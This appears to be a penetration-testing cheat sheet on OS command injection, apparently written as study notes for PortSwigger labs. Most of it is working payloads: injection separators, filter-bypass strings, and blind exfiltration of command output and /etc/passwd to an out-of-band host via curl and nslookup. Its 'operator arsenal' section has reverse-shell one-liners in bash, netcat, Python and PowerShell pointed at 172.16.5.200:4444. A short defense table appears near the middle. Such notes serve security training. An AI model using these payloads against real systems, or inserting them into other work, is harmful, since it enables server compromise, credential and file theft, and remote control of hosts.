# 💻 OS Command Injection
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** User input is passed into a shell command (ping tools, PDF/image converters, admin utilities) without sanitization.
>
> **FLOW:** FIND SHELL-BACKED FEATURE → INJECT SEPARATOR → CONFIRM EXEC → BLIND? USE OOB/TIME → GET SHELL
>
> **PRIMARY CHECKS:** `;` `|` `||` `&` `&&` `` `cmd` `` `$(cmd)` `%0a`
>
> **GOAL:** Run arbitrary OS commands on the server → read files, pivot, reverse shell.

---

## 🎯 OBJECTIVE

Any feature that "shells out" (network tools, file converters, backups) is a candidate. You chain your own command onto the intended one using shell metacharacters, then — if no output comes back — fall back to **blind** confirmation via timing or out-of-band DNS/HTTP.

---

# 🔎 01 — DETECTION

> [!CHECK]
> Append a separator + a benign command to a parameter and look for its output, a delay, or an OAST hit.

```bash
; id
| id
|| id
& id
&& id
`id`
$(id)
%0a id          # newline (URL-encoded) — works where others are filtered
```

---

# 💥 02 — EXPLOITATION

## Inline (output returned)
```bash
127.0.0.1; id
127.0.0.1 && whoami
127.0.0.1 | cat /etc/passwd
```

## Blind — Time-based
> [!WHEN]
> No command output in the response.
```bash
127.0.0.1 & ping -c 10 127.0.0.1 &      # ~10s delay = injection confirmed
127.0.0.1 & sleep 10 &
```

## Blind — Out-of-Band (OAST)
> [!WHEN]
> No output *and* no reliable timing — exfiltrate via DNS/HTTP to Collaborator.
```bash
& nslookup `whoami`.oast.site &
& curl https://oast.site/$(id | base64) &
# write output to a web-reachable file as a fallback
& whoami > /var/www/html/static/out.txt &
```

## Filter / space bypass
```bash
cat</etc/passwd            # no spaces: < instead of space
cat${IFS}/etc/passwd       # ${IFS} = internal field separator
/???/??t${IFS}/etc/passwd  # wildcards
who$@ami ; w\ho\am\i       # break up keywords
```

## To a shell
```bash
; bash -c 'bash -i >& /dev/tcp/172.16.5.200/4444 0>&1'
```

---

# 🧭 03 — SEPARATOR CHEAT

| Char | Behaviour | Notes |
|---|---|---|
| `;` | run both | Linux (not cmd.exe) |
| `&&` | run 2nd if 1st succeeds | both OSes |
| `\|\|` | run 2nd if 1st fails | both OSes |
| `\|` | pipe 1st into 2nd | both OSes |
| `` ` `` / `$()` | command substitution | Linux shells |
| `%0a` | newline | great vs filters |

---

# 🧪 04 — VERIFICATION

> [!SUCCESS]
> `id`/`whoami` output appears, the response delays by exactly your `sleep` value, or your Collaborator receives the DNS/HTTP lookup containing command output.

---

# 🛡️ 05 — DEFENSE

| Control | Why |
|---|---|
| Avoid shelling out | Use native language APIs instead of `system()`/`exec()` |
| Parameterized exec | Pass args as an array, never build a shell string |
| Allowlist input | Validate against strict expected values (e.g. an IP regex) |
| Least privilege | The web user shouldn't read `/etc/shadow` or write web root |

---

# ⚡ 06 — QUICK REFERENCE

| Goal | Payload |
|---|---|
| Detect | `; id` · `& id &` · `` `id` `` · `$(id)` |
| Time blind | `& ping -c 10 127.0.0.1 &` |
| OOB | `` & nslookup `whoami`.oast.site & `` |
| No spaces | `cat${IFS}/etc/passwd` |
| Shell | `; bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'` |

---

# 🧠 07 — MUST REMEMBER

> [!ABSTRACT]
> **If you see no output, you're not done — you're blind.** Prove it with a 10-second `sleep`/`ping` or a Collaborator DNS hit before moving on. `&` is the most reliable separator for blind cases because it runs your command regardless of the first one's result. When keywords/spaces are filtered, `${IFS}`, wildcards, and `%0a` get you through.

---

# 🧰 OPERATOR ARSENAL

### Reverse shells (drop after confirming exec)
```bash
; bash -c 'bash -i >& /dev/tcp/172.16.5.200/4444 0>&1'
; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 172.16.5.200 4444 >/tmp/f
; python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("172.16.5.200",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("bash")'
# Windows
& powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('172.16.5.200',4444);$s=$c.GetStream();..."
```
### Filter bypass bank
```bash
cat${IFS}/etc/passwd          cat$IFS$9/etc/passwd
/???/c?t /etc/passwd          w'h'o'a'm'i'      who$@ami
{cat,/etc/passwd}             cat</etc/passwd
$(printf '\x69\x64')          `rev<<<'di'`
X=$'cat\x20/etc/passwd';$X
```
### Blind confirmation
```bash
& ping -c 10 127.0.0.1 &            # ~10s delay
& nslookup $(whoami).oast.site &    # DNS exfil
& curl --data @/etc/passwd oast.site &
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Tried all separators (`;` `&` `&&` `||` `|` `` ` `` `$()` `%0a`)
> - [ ] If no output → confirmed blind via time (`sleep 10`) or OAST DNS
> - [ ] Defeated space/keyword filters (`${IFS}`, wildcards, quotes)
> - [ ] Upgraded to interactive reverse shell + stabilised (pty)
> - [ ] Noted OS (Linux/Windows) and chose matching separators/shell

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
